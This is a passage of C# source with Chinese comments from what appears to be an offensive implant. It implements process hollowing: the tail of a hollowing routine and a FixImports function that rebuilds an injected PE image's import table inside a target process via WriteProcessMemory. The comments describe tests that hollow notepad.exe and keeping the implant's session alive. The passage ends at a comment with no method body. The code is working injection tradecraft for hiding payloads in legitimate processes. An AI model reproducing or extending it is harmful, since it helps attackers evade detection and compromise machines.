            catch (Exception ex)
            {
                sb.Append("[FAIL] 镂空异常：").Append(ex.GetType().Name)
                  .Append(": ").Append(ex.Message).Append("\n");
            }
            finally
            {
                try { if (pi.hProcess != IntPtr.Zero) CloseHandle(pi.hProcess); } catch (Exception) { }
                try { if (pi.hThread != IntPtr.Zero) CloseHandle(pi.hThread); } catch (Exception) { }
            }
            return sb.ToString();
        }

        // FixImports 跑在独立线程里，返回值只能带回一个数；序号导入的失败
        // 明细另外用静态字段带回（每次调用前清零；hollow 在单会话内串行执行，
        // 不会并发进入这里）。
        static int s_ordMiss;
        static readonly StringBuilder s_ordDetail = new StringBuilder();

        /// <summary>
        /// 修复目标进程里新映像的导入表。
        ///
        /// 对每个导入描述符（IMAGE_IMPORT_DESCRIPTOR，20 字节）：
        ///   读 Name（DLL 名）→ 读 OriginalFirstThunk（INT，函数名数组）
        ///   逐项取函数名 → 本进程 GetProcAddress → 把地址写进 FirstThunk（IAT）
        ///
        /// 两种 thunk 都要处理：按名导入时 thunk 高位为 0，低 31/63 位是
        /// IMAGE_IMPORT_BY_NAME 的 RVA；按序号导入时最高位（x64 为 bit63）置位，
        /// 低 16 位是序号。序号导入不能跳过：notepad.exe 就有一条 COMCTL32.dll
        /// #345，跳过它目标进程会以 0xC0000138（STATUS_ORDINAL_NOT_FOUND）退出。
        /// </summary>
        static int FixImports(byte[] pe, IntPtr hProc, IntPtr mem,
                              int opt, int ddOff, StringBuilder sb)
        {
            s_ordMiss = 0;
            s_ordDetail.Length = 0;
            if (ddOff + 2 * 8 > pe.Length) return 0;
            int impRva = BitConverter.ToInt32(pe, ddOff + 1 * 8);
            int impSize = BitConverter.ToInt32(pe, ddOff + 1 * 8 + 4);
            if (impRva <= 0) return 0;

            int impPtr = RvaToOff(pe, impRva, opt);
            if (impPtr <= 0) return 0;

            int total = 0;
            int skipped = 0;
            int ordOk = 0, ordMiss = 0;
            for (int i = 0; i < 512; i++)
            {
                int d = impPtr + i * 20;
                if (d + 20 > pe.Length) break;
                int oft = BitConverter.ToInt32(pe, d + 0);      // OriginalFirstThunk
                int nameRva = BitConverter.ToInt32(pe, d + 12);
                int ft = BitConverter.ToInt32(pe, d + 16);      // FirstThunk (IAT)
                if (nameRva == 0 || ft == 0) break;

                int nameOff = RvaToOff(pe, nameRva, opt);
                if (nameOff <= 0) continue;
                string dll = ReadCStr(pe, nameOff);
                if (dll.Length == 0) continue;

                IntPtr hMod = GetModuleHandleA(dll);
                if (hMod == IntPtr.Zero)
                {
                    // 只在白名单里才真正 LoadLibrary。
                    //
                    // 最初对所有导入 DLL 无条件 LoadLibraryA，拿 notepad.exe 做镂空
                    // 测试时，它导入 CoreMessaging.dll / Windows.UI.dll 这些现代 UI
                    // 栈，这两个 DLL 在控制台进程里初始化会阻塞在 dispatcher 队列
                    // 上，直接把植入体的主线程钉死，整个会话失联。
                    if (SafeToLoad(dll)) hMod = LoadLibraryA(dll);
                    if (hMod == IntPtr.Zero)
                    {
                        skipped++;
                        continue;
                    }
                }

                int thunkRva = oft != 0 ? oft : ft;
                int thunkOff = RvaToOff(pe, thunkRva, opt);
                if (thunkOff <= 0) continue;

                for (int k = 0; k < 8192; k++)
                {
                    int t = thunkOff + k * 8;
                    if (t + 8 > pe.Length) break;
                    long val = BitConverter.ToInt64(pe, t);
                    if (val == 0) break;

                    IntPtr addr;
                    // IMAGE_ORDINAL_FLAG64 = 0x8000000000000000
                    // 按序号导入：thunk 的低 16 位就是序号本身，没有名字可查。
                    // 早期直接 continue 跳过，结果 notepad.exe 这类按序号导入的映像
                    // 镂空后 0xC0000138（STATUS_ORDINAL_NOT_FOUND），loader 找不到
                    // 序号，整张导入表放弃。
                    if ((val & unchecked((long)0x8000000000000000)) != 0)
                    {
                        int ordinal = (int)(val & 0xFFFF);
                        addr = GetProcAddressOrd(hMod, (IntPtr)ordinal);
                        if (addr == IntPtr.Zero)
                        {
                            ordMiss++;
                            if (s_ordDetail.Length < 400)
                                s_ordDetail.Append("       · ").Append(dll)
                                    .Append(" #").Append(ordinal).Append("\n");
                            continue;
                        }
                        ordOk++;
                    }
                    else
                    {
                        // 名字导入：RVA 只有低 31 位有效，但掩码必须用 64 位写法，
                        // 用 0x7FFFFFFF 会把 >2GB 的 RVA 截断。
                        int hintOff = RvaToOff(pe, (int)(val & 0x7FFFFFFFFFFFFFFFL), opt);
                        if (hintOff <= 0 || hintOff + 2 > pe.Length) continue;
                        string fn = ReadCStr(pe, hintOff + 2);      // 跳过 2 字节 hint
                        if (fn.Length == 0) continue;
                        addr = GetProcAddress(hMod, fn);
                        if (addr == IntPtr.Zero) continue;
                    }

                    byte[] ab = BitConverter.GetBytes(addr.ToInt64());
                    UIntPtr got;
                    WriteProcessMemory(hProc, (IntPtr)(mem.ToInt64() + ft + k * 8),
                                       ab, (UIntPtr)8, out got);
                    total++;
                }
            }
            if (ordOk > 0 || ordMiss > 0)
            {
                sb.Append("[--]   序号导入：成功 ").Append(ordOk)
                  .Append(" / 失败 ").Append(ordMiss).Append("\n");
                sb.Append(s_ordDetail);
            }
            s_ordMiss = ordMiss;
            if (skipped > 0)
                sb.Append("[WARN] ").Append(skipped)
                  .Append(" 个 DLL 未加载（不在白名单，避免初始化阻塞）\n");
            return total;
        }

        /// <summary>
        /// 判断一个 DLL 是否可以在当前进程里安全 LoadLibrary。
        /// 只放行系统基础库和已知无副作用的库，排除现代 UI / COM 激活 / 音频 /
        /// 图形栈，它们在非 GUI 进程里初始化时可能阻塞（实测 CoreMessaging.dll
        /// 会钉死主线程）。
        /// </summary>
    }
}
